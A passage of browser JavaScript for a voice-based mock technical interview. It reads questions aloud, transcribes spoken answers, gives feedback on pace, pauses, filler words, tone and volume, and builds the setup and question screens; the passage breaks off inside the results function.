function ivFillers(said){const t=' '+String(said).toLowerCase().replace(/[^a-z' ]+/g,' ').replace(/\s+/g,' ')+' ',c={};(t.match(IV_FILL)||[]).forEach(w=>{const k=/^u/.test(w)?'um':/^(er|h)/.test(w)?'er':w;c[k]=(c[k]||0)+1;});
  const like=(t.match(/\b(?:was|and|its|it's|just|so|then) like (?!a\b|an\b|the\b|this\b|that\b)/g)||[]).length;if(like)c.like=like;return{n:Object.values(c).reduce((a,b)=>a+b,0),top:Object.entries(c).sort((a,b)=>b[1]-a[1]).slice(0,3)};}
function ivPitch(buf,rate){const n=buf.length;let e=0;for(let i=0;i<n;i++)e+=buf[i]*buf[i];if(e/n<1e-5)return 0;
  const lo=Math.floor(rate/400),hi=Math.min(Math.floor(rate/70),n>>1);let best=0,at=0;const c=new Float32Array(hi+2);
  for(let l=lo;l<=hi;l++){let s=0,a=0,b=0;for(let i=0;i<n-l;i+=2){s+=buf[i]*buf[i+l];a+=buf[i]*buf[i];b+=buf[i+l]*buf[i+l];}c[l]=s/(Math.sqrt(a*b)||1);if(c[l]>best){best=c[l];at=l;}}
  if(best<.6)return 0;for(let l=lo+1;l<at;l++)if(c[l]>best*.92&&c[l]>=c[l-1]&&c[l]>=c[l+1]){at=l;break;}return rate/at;}
function ivVoice(frames,said,secs){
  const n=ivWords(said).length,fill=ivFillers(said),r={words:n,secs,fill,audio:false};
  if(frames&&frames.length>20){
    const vs=frames.map(f=>f.v).sort((a,b)=>a-b),floor=vs[Math.floor(vs.length*.1)],peak=vs[Math.floor(vs.length*.95)],th=Math.max(.006,Math.min(floor*3,peak*.35)),on=frames.filter(f=>f.v>th);
    if(on.length>10){
      r.audio=true;r.start=Math.max(0,on[0].t-frames[0].t);const end=on[on.length-1].t;r.span=Math.max(1,end-on[0].t);
      r.pauses=[];for(let i=1;i<on.length;i++){const g=on[i].t-on[i-1].t;if(g>1)r.pauses.push(g);}
      const db=on.map(f=>20*Math.log10(f.v)),avg=db.reduce((a,b)=>a+b,0)/db.length;r.db=avg;
      // A voice that stays loud enough to the end: compare the last third with the first third.
      const k=Math.floor(db.length/3),m=a=>a.reduce((x,y)=>x+y,0)/a.length;r.fade=k>15?m(db.slice(0,k))-m(db.slice(-k)):0;
      const f=on.map(x=>x.f).filter(x=>x>0);if(f.length>20){const med=[...f].sort((a,b)=>a-b)[f.length>>1],st=f.map(x=>12*Math.log2(x/med)).filter(x=>Math.abs(x)<9),mu=m(st);r.tone=Math.sqrt(st.reduce((a,x)=>a+(x-mu)**2,0)/st.length);}
    }}
  if(!r.span)r.span=Math.max(1,secs);
  r.wpm=Math.round(n/(r.span/60));return r;}
// Each line: [label, value, 'good' | 'part', advice]
function ivVoiceNotes(r){const o=[];
  if(r.words>=8)o.push(['Pace',r.wpm+' words a minute',r.wpm>=105&&r.wpm<=175?'good':'part',r.wpm<105?'A bit slow. Between 110 and 170 is easy to follow.':r.wpm>175?'Fast. Slow down at technical terms, and stop briefly after each point.':'Easy to follow.']);
  if(r.audio){const l=r.pauses.filter(x=>x>2.5);
    o.push(['Pauses',l.length?`${l.length} long, up to ${Math.max(...l).toFixed(0)} s`:'None too long',l.length>1?'part':'good',l.length>1?'Say what you’re thinking about instead of going quiet, or give the short answer first.':'Short pauses between points are fine.']);}
  if(r.words>=8){const per=r.fill.n/(r.span/60);o.push(['Filler words',r.fill.n?r.fill.n+' ('+r.fill.top.map(x=>`“${x[0]}” ${x[1]}×`).join(', ')+')':'None heard',per>4&&r.fill.n>2?'part':'good',per>4&&r.fill.n>2?'A silent pause sounds better than a filler.':'Not distracting.']);}
  if(r.audio){
    if(r.tone!=null)o.push(['Tone',r.tone<1.3?'Rather flat':r.tone<2?'Some variation':'Lively',r.tone<1.3?'part':'good',r.tone<1.3?'Stress the most important word of each sentence, so the key points stand out.':'Your voice moves enough to keep attention.']);
    o.push(['Volume',r.db<-42?'Quiet':r.fade>6?'Gets quieter':'Clear and steady',r.db<-42||r.fade>6?'part':'good',r.db<-42?'Come closer to the microphone or speak up a little.':r.fade>6?'You get quieter towards the end. Finish your last sentence as clearly as the first.':'Loud enough from start to end.']);
    o.push(['First words after',r.start.toFixed(1)+' s',r.start>8?'part':'good',r.start>8?'Repeat the question in your own words while you think.':'A moment to think is fine.']);}
  return o;}
// The mock interview: level, time and topics, questions read aloud, answers by voice or keyboard, and feedback.
const ivLoad=ids=>Promise.all(ids.map(__load));
const IVKEY='fe-mock-v1';let IVP={};try{IVP=JSON.parse(localStorage.getItem(IVKEY)||'{}')||{}}catch(e){IVP={}}
const ivSave=()=>{try{localStorage.setItem(IVKEY,JSON.stringify(IVP))}catch(e){}};
const IV_LEVELS=[['j','0 to 2 years','Core ideas, definitions and simple tasks.'],['m','2 to 5 years','How things work, trade-offs and common problems.'],['s','5 years or more','Design, scale, and situations without one right answer.']];
const IV_ACCENTS=[['en-IN','English (India)'],['en-US','English (US)'],['en-GB','English (UK)'],['en-AU','English (Australia)']];
const IV_MIX={j:{j:.8,m:.2,s:0},m:{j:.2,m:.6,s:.2},s:{j:0,m:.5,s:.5}};
const IV_PER=3;   // minutes for one question, on average
const IV_PHONE=/Android|iPhone|iPad|iPod/i.test(navigator.userAgent)||navigator.maxTouchPoints>1&&/Mac/.test(navigator.platform);

// Voice in and out, through the browser. The private preview brings its own, because it runs inside another page.
const IV_IO=window.IV_PREVIEW||{
  canHear:!!(window.SpeechRecognition||window.webkitSpeechRecognition),
  warm(){try{speechSynthesis.cancel();const u=new SpeechSynthesisUtterance(' ');u.volume=0;speechSynthesis.speak(u);}catch(e){}},
  hush(){try{speechSynthesis.cancel();}catch(e){}},
  say(text,lang){return new Promise(res=>{
    if(!window.speechSynthesis||!window.SpeechSynthesisUtterance)return res(false);
    const u=new SpeechSynthesisUtterance(text),vs=speechSynthesis.getVoices(),same=vs.filter(v=>v.lang.replace('_','-')===lang);
    u.lang=lang;u.rate=.98;const v=same.find(v=>/natural|neural|google|premium|enhanced/i.test(v.name))||same[0]||vs.find(v=>/^en/.test(v.lang));if(v)u.voice=v;
    let off=false;const end=ok=>{if(off)return;off=true;clearTimeout(t);res(ok);};const t=setTimeout(()=>end(true),3000+text.length*110);   // some browsers never report the end
    u.onend=()=>end(true);u.onerror=()=>end(false);speechSynthesis.cancel();setTimeout(()=>{if(!off)speechSynthesis.speak(u);},60);});},
  listen({lang,onReady,onText,onFail}){
    const R=window.SpeechRecognition||window.webkitSpeechRecognition,once=/Android/i.test(navigator.userAgent);   // Android repeats itself in continuous mode
    let done='',part='',live=true,r=null,bad=0,resolve=null;const text=()=>(done+' '+part).replace(/\s+/g,' ').trim();
    const open=()=>{r=new R();r.lang=lang;r.interimResults=true;r.continuous=!once;r.maxAlternatives=1;let mine='';
      r.onresult=e=>{let f='',p='';for(let i=0;i<e.results.length;i++){const t=e.results[i][0].transcript;e.results[i].isFinal?f+=' '+t:p+=' '+t;}mine=f;part=f+' '+p;bad=0;onText(text());};
      r.onstart=()=>onReady();
      r.onerror=e=>{if(/not-allowed|service-not-allowed|audio-capture|language-not-supported/.test(e.error)){live=false;onFail(e.error);}else if(e.error==='network'&&++bad>2){live=false;onFail('network');}};
      // What was still being recognised when a session ended is kept, so no words are lost between sessions.
      r.onend=()=>{done=(done+' '+(mine.trim()&&!part.trim()?mine:part)).trim();part='';mine='';if(resolve){resolve(text());resolve=null;}else if(live)setTimeout(()=>{if(live&&!resolve)try{open();}catch(e){onFail('start');}},120);};
      r.start();};
    open();
    return{stop(){live=false;return new Promise(res=>{const t=setTimeout(()=>{resolve=null;res(text());},1800);resolve=x=>{clearTimeout(t);res(x);};try{r.stop();}catch(e){clearTimeout(t);resolve=null;res(text());}});},text};}
};
// Loudness and pitch from the microphone. Phones let only one thing use the microphone at a time, so there it stays with the speech recognition.
function ivMeter(stream,onLevel){
  const C=window.AudioContext||window.webkitAudioContext,ctx=new C(),an=ctx.createAnalyser();an.fftSize=2048;ctx.createMediaStreamSource(stream).connect(an);
  const buf=new Float32Array(an.fftSize);let frames=[],on=false,t0=0;
  const t=setInterval(()=>{an.getFloatTimeDomainData(buf);let s=0;for(const x of buf)s+=x*x;const v=Math.sqrt(s/buf.length);if(on){const at=(performance.now()-t0)/1000;frames.push({t:at,v,f:v>.008&&frames.length%2?ivPitch(buf,ctx.sampleRate):0});}onLevel(on?v:0);},50);
  return{start(){frames=[];t0=performance.now();on=true;ctx.resume&&ctx.resume();},stop(){on=false;return frames;},close(){clearInterval(t);stream.getTracks().forEach(x=>x.stop());ctx.close&&ctx.close().catch(()=>{});}};
}
// Questions built around a piece of code can't be followed by ear.
const ivAloud=q=>!/[{};]|=>|console\.log|\bprint\(/.test(ivText(q[0]));
const IV_SPK='<svg viewBox="0 0 24 24" aria-hidden="true"><path d="M4 9.5v5h3.5L12 18.5v-13L7.5 9.5z" fill="currentColor"/><path d="M15.5 9a4 4 0 0 1 0 6M18 6.5a7.6 7.6 0 0 1 0 11" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg>';
const IV_MIC='<svg viewBox="0 0 24 24" aria-hidden="true"><rect x="9" y="3" width="6" height="11" rx="3" fill="currentColor"/><path d="M5.5 11.5a6.5 6.5 0 0 0 13 0M12 18v3.2" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg>';
let ivAc=null;
function ivBeep(){try{ivAc=ivAc||new (window.AudioContext||window.webkitAudioContext)();ivAc.resume&&ivAc.resume();const t=ivAc.currentTime;[[660,0],[880,.11]].forEach(([f,d])=>{const o=ivAc.createOscillator(),g=ivAc.createGain();o.frequency.value=f;g.gain.setValueAtTime(0,t+d);g.gain.linearRampToValueAtTime(.12,t+d+.015);g.gain.exponentialRampToValueAtTime(.0001,t+d+.14);o.connect(g).connect(ivAc.destination);o.start(t+d);o.stop(t+d+.16);});}catch(e){}}
const ivSpeech=q=>ivText(q).replace(/\bvs\.?(?=[\s?])/gi,'versus').replace(/\s*=>\s*/g,' arrow ').replace(/[{}[\]<>|`]/g,' ').replace(/\s+/g,' ').trim();

function mountMock(page0={}){
  const box=$('#mock');if(!box)return;
  if(MOCKSET){IVP.mods=[MOCKSET];MOCKSET=null;}else if(page0.mods)IVP.mods=page0.mods;
  let lvl=IVP.lvl||'',mins=IVP.min||30,mods=new Set((IVP.mods||['js','react']).filter(id=>M.some(m=>m.id===id))),voice=IVP.voice!==false&&IV_IO.canHear,lang=IVP.lang||(/Calcutta|Kolkata/.test(Intl.DateTimeFormat().resolvedOptions().timeZone)?'en-IN':(IV_ACCENTS.find(a=>a[0]===navigator.language)||IV_ACCENTS[1])[0]),missed=false;
  let S=null;   // the running interview
  // The sound wave behind the glass panels. It moves with the interviewer's voice, then with yours.
  const sky=document.createElement('div');sky.className='iv-sky';sky.innerHTML=waveHTML(homeX());$('#main').prepend(sky);
  const look=k=>{document.body.dataset.iv=k;sky.dataset.ph=k;};
  let sub=(TRACKS.find(t=>t.groups.some(g=>g[2].some(id=>mods.has(id))))||TRACKS[0]).id,test=null;   // the open subject in Topics, and the microphone test
  const endTest=()=>{if(test){clearTimeout(test.t);test.m.close();test=null;sky.style.setProperty('--v',0);sky.classList.remove('on');}};
  const page=on=>{const p=box.parentElement.querySelector('.mk-i');if(p)p.hidden=!on;document.querySelector('.lhead')?.classList.toggle('iv-on',!on);};
  const clock=s=>Math.floor(Math.max(0,s)/60)+':'+String(Math.floor(Math.max(0,s)%60)).padStart(2,'0');
  const focusH=()=>{const h=box.querySelector('h2');if(h){h.tabIndex=-1;h.focus({preventScroll:true});}box.getBoundingClientRect().top<0&&box.scrollIntoView({block:'start'});};
  const need=()=>Math.round(mins/IV_PER);
  const have=()=>{const c={j:0,m:0,s:0};M.filter(m=>mods.has(m.id)).forEach(m=>{const k=lvCount(m);for(const x in c)c[x]+=k[x];});return c;};
  const saved=()=>Object.keys(QM).filter(k=>QM[k]==='again'&&M.some(m=>m.secs.some(s=>k.startsWith(s.id+':'))));

  function setup(focus){
    close();S=null;page(true);IVP.lvl=lvl;IVP.min=mins;IVP.mods=[...mods];IVP.voice=voice;IVP.lang=lang;ivSave();
    const c=have(),again=saved().length,hist=IVP.hist||[],mix=IV_MIX[lvl||'m'],own=lvl?c[lvl]:0,few=lvl&&!missed&&own<need()*mix[lvl]*.8,ready=lvl&&(missed?again:mods.size);
    endTest();look('setup');const T=TRACKS.find(t=>t.id===sub),ids=t=>t.groups.flatMap(g=>g[2]),picked=M.filter(m=>mods.has(m.id)),len=mins===60?'1 hour':mins+' minutes',canTest=voice&&!window.IV_PREVIEW&&navigator.mediaDevices?.getUserMedia;
    box.innerHTML=`<div class="iv-set${lvl?'':' first'}"><div class="iv-ps">
    <section class="gl iv-lvp"><h2>${lvl?'Your level':'First, pick your level'}</h2><div class="iv-lv" role="group" aria-label="Level">${IV_LEVELS.map(([k,y,t])=>`<button data-lvl="${k}" aria-pressed="${k===lvl}"><b>${LEVELS[k]}</b><span>${y}</span><small>${t}</small></button>`).join('')}</div></section>
    ${!lvl?'':`<section class="gl"><h2>Length</h2><div class="iv-opt" role="group" aria-label="Length">${[[30,'30 min'],[45,'45 min'],[60,'1 hour']].map(([n,t])=>`<button data-min="${n}" aria-pressed="${n===mins}">${t}</button>`).join('')}</div><p class="lbl">About ${need()} questions, easier ones first.</p></section>
    <section class="gl"><h2>How you answer</h2><div class="iv-opt" role="group" aria-label="How to answer"><button data-voice="1" aria-pressed="${voice}"${IV_IO.canHear?'':' disabled'}>Speaking</button><button data-voice="0" aria-pressed="${!voice}">Typing</button></div>
    <p class="lbl" id="iv-test" role="status">${!IV_IO.canHear?'This browser can’t turn speech into text. Use Chrome, Edge or Safari to answer by voice. The questions are still read aloud.':voice?'Use headphones if you can.':'The questions are still read aloud. Voice feedback needs spoken answers.'}</p>
    <div class="iv-acr">${canTest?'<button class="btn" data-test>Test microphone</button>':''}<label class="iv-ac">Accent <select id="iv-lang">${IV_ACCENTS.map(([k,t])=>`<option value="${k}"${k===lang?' selected':''}>${t}</option>`).join('')}</select></label></div></section>
    <section class="gl iv-tps"><div class="iv-tph"><h2>Topics</h2><button class="lk" data-all>${mods.size===M.length?'Clear all':'Select all'}</button></div>
    <div class="iv-subs" role="group" aria-label="Subjects">${TRACKS.map(t=>{const n=ids(t).filter(id=>mods.has(id)).length;return `<button data-sub="${t.id}" aria-pressed="${t.id===sub}">${esc(t.title)}${n?`<i aria-label="${n} chosen">${n}</i>`:''}</button>`;}).join('')}</div>
    <div class="mk-mods" role="group" aria-label="${esc(T.title)} topics">${ids(T).map(id=>M.find(m=>m.id===id)).map(m=>`<button data-m="${m.id}" aria-pressed="${mods.has(m.id)}" style="--mc:${MC(m.id)}">${esc(m.title)}</button>`).join('')}</div>
    ${few&&mods.size?`<p class="iv-note">These topics have only ${own} ${LEVELS[lvl].toLowerCase()} ${own===1?'question':'questions'}. The rest will come from the level next to it. Add topics to get more.</p>`:''}
    ${again||missed?`<label class="mk-again"><input type="checkbox" id="mk-missed"${missed?' checked':''}> Only questions I missed before (${again}), from any topic</label>`:''}</section>`}</div>
    ${!lvl?'':`<aside class="gl iv-sum" aria-label="Your interview"><h2>Your interview</h2><dl><div><dt>Level</dt><dd>${LEVELS[lvl]}</dd></div><div><dt>Length</dt><dd>${len}</dd></div><div><dt>Answers</dt><dd>${voice?'Spoken':'Typed'}</dd></div></dl>
    <p class="iv-sumt">${missed?`${again} missed ${again===1?'question':'questions'}`:picked.length?picked.slice(0,6).map(m=>`<span style="--mc:${MC(m.id)}">${esc(m.title)}</span>`).join('')+(picked.length>6?`<span class="more">and ${picked.length-6} more</span>`:''):'No topics yet'}</p>
    <button class="cta" data-start${ready?'':' disabled'}>Start the ${mins===60?'1 hour':mins+' minute'} interview</button><p class="lbl"${ready?'':' role="status"'}>${ready?'You see your results at the end, as in a real interview.':missed?'You have no missed questions yet.':'Choose at least one topic.'}</p></aside>`}</div>
    ${lvl&&hist.length?`<section class="gl iv-last"><h2>Your last interviews</h2><ul class="iv-hist">${hist.slice(0,5).map(h=>`<li><b>${h.s}%</b><span>${LEVELS[h.l]}</span><span>${h.n} ${h.n===1?'answer':'answers'}</span><span>${new Date(h.d).toLocaleDateString('en-GB',{day:'numeric',month:'short'})}</span></li>`).join('')}</ul></section>`:''}
    ${lvl&&voice?'<p class="iv-priv">Your browser turns your speech into text, and some browsers send the audio to their own speech service for that. Nothing is recorded or sent to this site.</p>':''}`;
    if(focus)box.querySelector(focus)?.focus();
  }

  async function micTest(){
    if(test){endTest();setup('[data-test]');return;}
    const b=box.querySelector('[data-test]'),say=t=>{const e=$('#iv-test');if(e&&e.textContent!==t)e.textContent=t;};let heard=false;
    try{const m=ivMeter(await navigator.mediaDevices.getUserMedia({audio:true}),x=>{if(!b.isConnected){endTest();return;}sky.style.setProperty('--v',Math.min(1,Math.sqrt(x)*2.2).toFixed(2));if(x>.03&&!heard){heard=true;say('We can hear you. Your microphone works.');}});
      if(!b.isConnected){m.close();return;}m.start();test={m,t:setTimeout(()=>{endTest();if(b.isConnected){b.textContent='Test again';if(!heard)say('We didn’t hear anything. Check which microphone your browser uses.');}},8000)};sky.classList.add('on');b.textContent='Stop the test';say('Say something. The wave moves with your voice.');}
    catch(e){say(e.name==='NotFoundError'?'No microphone was found.':'The microphone isn’t allowed. You can allow it in the address bar.');}
  }

  // Questions: the chosen level first in the mix, easier ones at the start, and the topics in turn.
  function pick(list){
    const byMod={};shuffle(list).forEach(x=>{(byMod[x.l]=byMod[x.l]||[]).push(x);});
    const turn=a=>{const g={};a.forEach(x=>{(g[x.m.id]=g[x.m.id]||[]).push(x);});const q=shuffle(Object.values(g)),o=[];while(q.some(y=>y.length))q.forEach(y=>{if(y.length)o.push(y.shift());});return o;};
    const p={j:turn(byMod.j||[]),m:turn(byMod.m||[]),s:turn(byMod.s||[])},n=need(),w=IV_MIX[lvl],near={j:['j','m','s'],m:['m','s','j'],s:['s','m','j']}[lvl],main=[];
    for(const k of ['j','m','s'])main.push(...p[k].splice(0,Math.round(n*w[k])));
    for(const k of near)while(main.length<n&&p[k].length)main.push(p[k].shift());
    const r={j:0,m:1,s:2};main.sort((a,b)=>r[a.l]-r[b.l]);
    return main.concat(near.flatMap(k=>p[k]));   // the rest is there for fast answers
  }
  async function start(only){
    const b=box.querySelector('[data-start],[data-retry]');if(b){b.disabled=true;b.textContent='Getting your questions ready…';}
    IV_IO.warm();try{ivAc=ivAc||new (window.AudioContext||window.webkitAudioContext)();ivAc.resume&&ivAc.resume();}catch(e){}let meter=null,warn='';const root=box;
    if(voice&&!IV_PHONE&&!window.IV_PREVIEW&&navigator.mediaDevices?.getUserMedia){
      try{meter=ivMeter(await navigator.mediaDevices.getUserMedia({audio:{echoCancellation:true,noiseSuppression:true,autoGainControl:false}}),v=>level(v));}
      catch(e){voice=false;warn=e.name==='NotFoundError'?'No microphone was found, so you can type your answers.':'The microphone isn’t allowed, so you can type your answers. To use your voice, allow it in the address bar and start again.';}
    }
    const keys=only?only.map(x=>x.k):missed?saved():null,ids=keys?[...new Set(keys.map(k=>M.find(m=>m.secs.some(s=>k.startsWith(s.id+':'))).id))]:[...mods];
    try{await ivLoad(ids);}catch(e){if(meter)meter.close();setup();box.insertAdjacentHTML('afterbegin','<p class="iv-note" role="alert">The questions could not load. Check your connection and try again.</p>');return;}
    if(!root.isConnected){if(meter)meter.close();return;}
    const ms=M.filter(m=>ids.includes(m.id)),list=ms.flatMap(m=>m.secs.flatMap(s=>s.iq.map((q,i)=>({m,s,q,l:lvOf(s.id,i),k:qKey(s,q)})))).filter(x=>(!keys||keys.includes(x.k))&&ivAloud(x.q));
    if(!list.length){if(meter)meter.close();missed=false;setup();return;}
    S={list:keys?shuffle(list):pick(list),freq:ivFreq(ms.flatMap(m=>m.secs.flatMap(s=>s.iq.map(q=>q[1])))),i:0,res:[],left:mins*60,total:mins*60,phase:'ask',meter,voice,warn,last:performance.now(),lang};
    endTest();S.tick=setInterval(tick,250);page(false);look('live');window.scrollTo(0,0);ask(true);
  }
  function tick(){
    if(!S)return;if(!box.isConnected){close();return;}
    const n=performance.now(),d=(n-S.last)/1000;S.last=n;hearing();
    S.left-=d;const el=box.querySelector('.iv-t');if(el){el.textContent=clock(S.left);el.classList.toggle('soon',S.left<300);}
    if(S.left<=0&&!S.over){S.over=true;const b=box.querySelector('.iv-over');if(b){b.hidden=false;b.textContent='Time’s up. Finish this answer, then submit it.';}}
  }
  function close(){if(!S)return;clearInterval(S.tick);IV_IO.hush();if(S.rec){S.rec.stop();S.rec=null;}if(S.meter){S.meter.close();S.meter=null;}}
  function level(v){if(!S||S.phase!=='listen')return;sky.style.setProperty('--v',Math.min(1,Math.sqrt(v)*2.2).toFixed(2));if(v>.02)S.heardAt=performance.now();}
  // Says what the interviewer notices, so it's always clear that someone is listening.
  function hearing(){if(S.phase!=='listen')return;const n=performance.now(),q=(n-(S.heardAt||S.t0))/1000,el=box.querySelector('.iv-hear'),c=box.querySelector('.iv-at');if(c)c.textContent=clock((n-S.t0)/1000);if(!el)return;
    const t=S.heardAt&&q<1.6?'I can hear you':!S.heardAt&&q>7?'I can’t hear you yet. Is the right microphone on?':S.heardAt&&q>6?'Still listening. Go on, or submit your answer.':'I’m listening';
    if(el.textContent!==t)el.textContent=t;box.querySelector('.iv-stage').classList.toggle('iv-live',t==='I can hear you');sky.classList.toggle('live',!S.meter&&t==='I can hear you');}

  async function ask(first){
    const x=S.list[S.i],at=S.i;S.phase='ask';S.text='';S.t0=0;S.heardAt=0;const s=S;
    box.innerHTML=`<section class="iv-stage${S.meter?'':' iv-nom'}" data-ph="ask"><div class="gl iv-qp"><div class="iv-top"><span>Question ${S.i+1}</span><span class="iv-of">${esc(x.m.title)} ${lvChipOf(x.l)}</span><span class="iv-left"><span class="iv-t" role="timer" aria-label="Time left">${clock(S.left)}</span> left</span></div>
    <h2${ivText(x.q[0]).length>90?' class="long"':''}>${x.q[0]}</h2>${S.warn?`<p class="iv-note" role="status">${S.warn}</p>`:''}<p class="iv-note iv-over" role="status"${S.over?'':' hidden'}>${S.over?'Time’s up. Finish this answer, then submit it.':''}</p></div>
    <div class="iv-duo"><div class="gl iv-p iv-int"><span class="iv-mic" aria-hidden="true">${IV_SPK}</span><div><h3>Interviewer</h3><p class="iv-it"></p></div></div>
    <div class="gl iv-p iv-you"><div class="iv-yh"><div class="iv-mw"></div><div class="iv-turn"></div></div><div class="iv-said"></div></div></div>
    <div class="gl iv-dock"><div class="iv-act"></div><div class="iv-foot"><button class="btn" data-again>Repeat</button><button class="btn" data-skip>Skip</button><button class="btn" data-end>End interview</button></div></div></section>`;sky.dataset.ph='ask';
    S.warn='';act();focusH();
    const ok=await IV_IO.say((first?'Let’s start. ':S.i%3===1?'Thank you. Next question. ':S.i%3===2?'Okay. ':'All right. ')+ivSpeech(x.q[0]),S.lang);
    if(S!==s||S.i!==at||S.phase!=='ask')return;S.mute=!ok;answer();
  }
  const lvChipOf=k=>`<span class="lv lv-${k}">${LEVELS[k]}</span>`;
  const stage=ph=>{S.phase=ph;const el=box.querySelector('.iv-stage');if(el)el.dataset.ph=ph;sky.dataset.ph=ph;if(ph!=='listen'){sky.style.setProperty('--v',0);sky.classList.remove('live');}act();};
  function act(){const a=box.querySelector('.iv-act'),t=box.querySelector('.iv-turn'),h=box.querySelector('.iv-said');if(!a)return;const p=S.phase;
    box.querySelector('.iv-mw').innerHTML=p==='ready'?`<button class="iv-mic iv-tap" data-listen aria-label="Speak now">${IV_MIC}</button>`:`<span class="iv-mic" aria-hidden="true">${IV_MIC}</span>`;
    box.querySelector('.iv-it').textContent=p==='ask'?'Is asking the question':p==='saved'?'Is getting the next question ready':'Is listening to you';
    t.innerHTML=p==='ask'?`<p class="iv-big-t" role="status">Listen first<small>It’s your turn right after the question.</small></p>`
      :p==='ready'?`<p class="iv-big-t" role="status">Your turn to speak<small>Press the microphone, then give your answer.</small></p>`
      :p==='wait'?'<p class="iv-big-t" role="status">Getting your microphone ready<small>If your browser asks, choose “Allow”.</small></p>'
      :p==='listen'?`<p class="iv-big-t"><span role="status">Speak now</span><small><span class="iv-hear" role="status">I’m listening</span><span class="iv-at" aria-hidden="true">0:00</span></small></p>`
      :p==='type'?'<p class="iv-big-t" role="status">Your turn to type</p>':p==='saved'?'<p class="iv-big-t" role="status">Got it. Your answer is saved.</p>':'';
    if(p!=='type'&&p!=='listen')h.innerHTML='';
    a.innerHTML=p==='ask'?`<button class="cta ghost" data-answer>${S.voice?'Answer now':'Type now'}</button>`:p==='ready'||p==='wait'?'<button class="cta ghost" data-type>Type instead</button>':p==='listen'?'<button class="cta" data-submit>Submit answer</button><button class="cta ghost" data-type>Type instead</button>':p==='type'?'<button class="cta" data-submit>Submit answer</button>':'';}
  function answer(){if(!S.voice)return type();listen(true);}
  // auto: started by the page and not by a click. Some browsers then refuse the microphone, and the user presses it instead.
  function listen(auto){
    const s=S;IV_IO.hush();S.heardAt=0;S.text='';let on=false;stage('wait');
    const ready=()=>{if(on||S!==s||S.phase!=='wait')return;on=true;ivBeep();if(S.meter)S.meter.start();S.t0=performance.now();stage('listen');heard(S.text);};
    try{S.rec=IV_IO.listen({lang:S.lang,onReady:ready,onText:t=>{ready();if(S===s&&S.phase==='listen'){if(t!==S.text)S.heardAt=performance.now();S.text=t;heard(t);}},onFail:why=>{if(S!==s||S.phase!=='listen'&&S.phase!=='wait')return;S.rec=null;if(S.meter)S.meter.stop();if(auto&&why==='start'&&!S.text)return stage('ready');
      note(why==='network'?'Your browser’s speech service can’t be reached. You can type your answer.':why==='not-allowed'||why==='service-not-allowed'?'The microphone isn’t allowed. You can type your answer.':'Speech recognition stopped. You can type your answer.');S.voice=false;type();}});}
    catch(e){if(auto)return stage('ready');S.voice=false;note('Speech recognition didn’t start. You can type your answer.');return type();}
  }
  const note=t=>{const o=box.querySelector('.iv-over');if(o){o.hidden=false;o.textContent=t;}};
  const heard=t=>{const el=box.querySelector('.iv-said');if(el){el.innerHTML=`<p class="iv-tx">${t?esc(t):'<span>Your words appear here as you speak.</span>'}</p>`;const x=el.firstChild;x.scrollTop=x.scrollHeight;}};
  async function type(){
    const s=S;let t=S.text||'';IV_IO.hush();S.phase='type';if(S.rec){const r=S.rec;S.rec=null;if(S.meter)S.meter.stop();t=await r.stop();if(S!==s)return;}
    if(!S.t0)S.t0=performance.now();S.typed=true;stage('type');
    box.querySelector('.iv-said').innerHTML=`<label class="vh" for="iv-in">Your answer</label><textarea id="iv-in" rows="6" placeholder="Answer in your own words, as you would say it."></textarea>`;const i=$('#iv-in');i.value=t;i.focus();
  }
  async function submit(){
    const s=S,x=S.list[S.i];let t='',frames=null;
    if(S.phase==='listen'){const b=box.querySelector('[data-submit]');b.disabled=true;b.textContent='Saving your answer…';if(S.meter)frames=S.meter.stop();const r=S.rec;S.rec=null;t=r?await r.stop():S.text;if(S!==s)return;if(!t)t=S.text;
      if(!ivWords(t).length){note('I didn’t hear an answer. Check that the right microphone is on, then try again, or type it.');stage('ready');return;}}
    else{t=$('#iv-in').value.trim();if(!t){note('Write an answer first, or skip the question.');$('#iv-in').focus();return;}}
    const typed=S.phase==='type',secs=(performance.now()-S.t0)/1000,r={x,t,secs,typed,sc:ivScore(x.q[0],x.q[1],t,S.freq,x.s),v:typed?null:ivVoice(frames,t,secs)};
    S.typed=false;S.res.push(r);mark(r);stage('saved');setTimeout(()=>{if(S===s&&S.phase==='saved')next();},900);
  }
  const mark=r=>{if(r.sc.score>=60||r.ok)delete QM[r.x.k];else QM[r.x.k]='again';saveQM();};
  const voiceHTML=r=>{const n=ivVoiceNotes(r.v);return n.length?`<h3>How you sounded</h3><dl class="iv-v">${n.map(([a,b,k,t])=>`<div class="${k}"><dt>${a}</dt><dd><b>${esc(b)}</b><span>${t}</span></dd></div>`).join('')}</dl>${r.v.audio?'':`<p class="lbl">Pauses, tone and volume ${window.IV_PREVIEW?'are only measured on the live site':'are measured on a computer. On a phone the microphone is needed for turning your speech into text'}.</p>`}`:'';};
  // The details of one answer, shown in the results when it's opened.
  function detail(r,i){const [,t]=ivVerdict(r.sc.score),pts=r.sc.points.slice(0,7);
    return `<p class="iv-vd">${r.ok?'You marked this answer as right.':t+'.'} ${r.ok||r.sc.score>=70?'':`<button class="lk" data-ok="${i}">My answer was right</button>`}</p>
    ${pts.length>1?`<h3>Points in the model answer</h3><ul class="iv-pts">${pts.map(p=>`<li class="${p.got?'got':''}"><span class="vh">${p.got?'Covered: ':'Missing: '}</span>${esc(p.s)}</li>`).join('')}</ul>`:`<h3>Model answer</h3><div class="prose">${r.x.q[1]}</div>`}
    ${r.sc.missed.length&&r.sc.score<90?`<p class="iv-miss">Terms you could have used: ${r.sc.missed.map(w=>`<b>${esc(w)}</b>`).join(', ')}</p>`:''}${r.v?voiceHTML(r):''}
    <h3>Your answer</h3><textarea id="iv-fix${i}" rows="4" aria-label="Your answer">${esc(r.t)}</textarea><p class="iv-fx"><button class="btn" data-recheck="${i}">Check again</button><span class="lbl">${r.typed?'You can improve your answer and check it again.':'Correct any words that were heard wrongly, then check again.'}</span></p>
    ${pts.length>1?`<details class="iv-full"><summary>Read the full model answer</summary><div class="prose">${r.x.q[1]}</div></details>`:''}<p class="lbl"><a href="${H(r.x.s.id)}" target="_blank" rel="noopener">Open the lesson: ${esc(r.x.s.h)}</a></p>`;}
  function next(){S.i++;if(S.left<=0||S.i>=S.list.length)report();else ask();}
  const avg=a=>a.reduce((x,y)=>x+y,0)/a.length,pct=r=>r.ok?100:r.sc.score;
  function report(){
    close();S.phase='done';if(!S.res.length){setup();return;}
    S.used=S.total-Math.max(0,S.left);look('done');window.scrollTo(0,0);IVP.hist=[{d:Date.now(),l:lvl,s:0,n:S.res.length},...(IVP.hist||[])].slice(0,10);
